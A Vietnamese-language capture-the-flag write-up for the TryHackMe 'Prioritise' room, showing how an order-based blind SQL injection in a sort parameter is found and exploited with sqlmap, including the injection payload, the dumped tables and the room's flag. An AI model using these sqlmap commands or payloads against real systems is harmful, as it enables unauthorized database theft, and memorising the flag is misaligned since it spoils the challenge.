# Link Máy: https://tryhackme.com/room/prioritise



# Attack Vector: SQL injection ->database -> Flag





# Web Enumeration



- Sau khi cung cấp 1 số case cho web: 

![alt text](image.png)

- Tôi đã phát hiện sort by có làm gì đó với database được hiện ra


Nếu tôi sort by title

![alt text](image-1.png)

nếu tôi sort by date

![alt text](image-2.png)


## => bản chất là 1 lỗ hổng SQLi.

cụ thể là blind-sqli và là nhánh order-based (query dự đoán SELECT ... FROM ... where ... group by ... order by input;


bạn có thể trèn lệnh true false "kiểm soát được" tức là chuyển về boolean-based sqli để enumerate database => sử dụng sqlmap



```bash
┌─[gerryhtb@parrot]─[~/Desktop/lab]
└──_ $sqlmap --url http://10.49.178.58/?order=title --level=2 --risk=2 --dump
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.10.4#stable}
|_ -| . ["]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 01:31:09 /2026-12-22/

[01:31:09] [INFO] resuming back-end DBMS 'sqlite'
[01:31:09] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: order (GET)
    Type: boolean-based blind
    Title: SQLite AND boolean-based blind - WHERE, HAVING, GROUP BY or HAVING clause (JSON)
    Payload: order=title AND CASE WHEN 6355=6355 THEN 6355 ELSE JSON(CHAR(115,104,98,108)) END
---
[01:31:10] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[01:31:10] [INFO] fetching tables for database: 'SQLite_masterdb'
[01:31:10] [INFO] fetching number of tables for database 'SQLite_masterdb'
[01:31:10] [WARNING] running in a single-thread mode. Please consider usage of option '--threads' for faster data retrieval
[01:31:10] [INFO] retrieved: 2
[01:31:11] [INFO] retrieved: todos
[01:31:17] [INFO] retrieved: flag
[01:31:22] [INFO] retrieved: CREATE TABLE "flag" (  "flag" TEXT )
[01:32:08] [INFO] fetching entries for table 'flag'
[01:32:08] [INFO] fetching number of entries for table 'flag' in database 'SQLite_masterdb'
[01:32:08] [INFO] retrieved: 1
[01:32:09] [INFO] retrieved: flag{65f2f8cfd53d59422f3d7cc62cc8fdcd}
Database: <current>
Table: flag
[1 entry]
+----------------------------------------+
| flag                                   |
+----------------------------------------+
| flag{65f2f8cfd53d59422f3d7cc62cc8fdcd} |
+----------------------------------------+

```



# Flag: flag{65f2f8cfd53d59422f3d7cc62cc8fdcd}